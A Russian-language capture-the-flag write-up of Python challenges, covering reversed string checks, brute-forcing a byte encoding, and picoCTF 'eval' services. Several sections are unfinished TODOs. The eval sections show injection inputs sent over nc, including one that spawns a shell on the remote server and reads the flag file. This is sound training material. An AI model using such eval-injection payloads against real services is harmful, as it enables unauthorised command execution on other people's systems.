Разбор [задачек по Питону](https://github.com/xairy/mipt-ctf/tree/master/02-python).

# Простые задачи

## simple

В программе происходит две проверки на корректность введенной строки.

Первая сравнивает `line[0::2]` (каждый второй символ исходной строки) с `faa8babcb4d573f1`.
Вторая сравнивает `line[-1:0:-2]` (каждый второй символ исходной строки в обратном порядке начиная с конца) с `bec86ad48f2419bf`.

Нужно восстановить строку из этих фрагментов.
Это можно сделать ручками, а можно воспользоваться тем же Питоном.

```
>>> a = 'faa8babcb4d573f1'
>>> b = 'bec86ad48f2419bf'
>>> b = b[::-1]
>>> zip(a, b)
[('f', 'f'), ('a', 'b'), ('a', '9'), ('8', '1'), ('b', '4'), ('a', '2'), ('b', 'f'), ('c', '8'), ('b', '4'), ('4', 'd'), ('d', 'a'), ('5', '6'), ('7', '8'), ('3', 'c'), ('f', 'e'), ('1', 'b')]
>>> ''.join([''.join(x) for x in zip(a, b)])
'ffaba981b4a2bfc8b44dda56783cfe1b'
```

```
$ ./simple.py 
ffaba981b4a2bfc8b44dda56783cfe1b
Success!
```

## bitwise

Эта программа считывает строку, побайтно шифрует ее, записывает ее в `user_arr` и затем сравнивает с `verify_arr`.
Как вариант, можно разобраться с тем, как именно шифруется каждый байт и по зашифрованному значению восстановить исходное.

Мы пойдем другим путем.
У байта может быть 256 различных значений.
Попробуем зашифровать каждое из этих значений, используя тот же самый алгоритм, которым шифруется введенная строка.
Сравнивая эти значения с каждым из чисел в списке `verify_arr`, мы восстановим искомую строку.

```
$ cat solve.py
verify_arr = [193, 35, 9, 33, 1, 9, 3, 33, 9, 225]
rv = []
for encrypted_byte in verify_arr:
  for i in xrange(0, 255):
    encrypted_i = ((((i << 5) | (i >> 3)) ^ 111) & 255)
    if encrypted_i == encrypted_byte:
      rv.append(chr(i))
print ''.join(rv)
```

```
$ ./solve.py
ub3rs3cr3t
```

## eval1

TODO

```
$ nc python.picoctf.com 6361
Welcome to mystery math!
Enter number 1> 1.0     
Enter number 2> (x - 7) * 6 / (-5)
Here ya go!  eval_is_best_thing_evar
```

## eval2

TODO

```
$ nc python.picoctf.com 6362
Master Mind Game
I've set my code. Guess it!
Rules: You should input your guesses as 5 digits separated by commas.
       I will respond by marking the correct digits with a 2, marking
       digits in the wrong place with a 1, and marking wrong digits 0.
guess> flag[0:5]
 --------------------- 
 | i | _ | a | r | e | 
 --------------------- 
 --------------------- 
 | 0 | 0 | 0 | 0 | 0 | 
 ---------------------
guess> flag[20:25]
 --------------------- 
 | r | m | i | n | d | 
 --------------------- 
 --------------------- 
 | 0 | 0 | 0 | 0 | 0 | 
 --------------------- 
guess> flag[21:26]
You must guess a 5-digit code!
```

## eval3

TODO

```
$ python
Python 2.7.6 (default, Mar 22 2014, 22:59:56) 
[GCC 4.8.2] on linux2
Type "help", "copyright", "credits" or "license" for more information.
>>> from os import path
>>> dir(path)
['__all__', '__builtins__', '__doc__', '__file__', '__name__', '__package__', '_joinrealpath', '_unicode', '_uvarprog', '_varprog', 'abspath', 'altsep', 'basename', 'commonprefix', 'curdir', 'defpath', 'devnull', 'dirname', 'exists', 'expanduser', 'expandvars', 'extsep', 'genericpath', 'getatime', 'getctime', 'getmtime', 'getsize', 'isabs', 'isdir', 'isfile', 'islink', 'ismount', 'join', 'lexists', 'normcase', 'normpath', 'os', 'pardir', 'pathsep', 'realpath', 'relpath', 'samefile', 'sameopenfile', 'samestat', 'sep', 'split', 'splitdrive', 'splitext', 'stat', 'supports_unicode_filenames', 'sys', 'walk', 'warnings']
```

```
$ nc python.picoctf.com 6363
Welcome to the food menu!
Which description do you want to read?
[ 0] $ 7.69 Chicken Asada Burrito
[ 1] $ 6.69 Beef Chow Mein
[ 2] $ 10.49 MeatBurger Deluxe
> path.os.execlp('sh', 'sh')
ls
run.sh
task3.py
your_flag_here
cat your_flag_here
eval_is_super_OSsome
```

http://jonathanzong.com/picoctf/2013/05/08/python-eval-3-110

## eval4

TODO

## eval5

http://jonathanzong.com/picoctf/2013/05/07/python-eval-5-140

## qrcode

TODO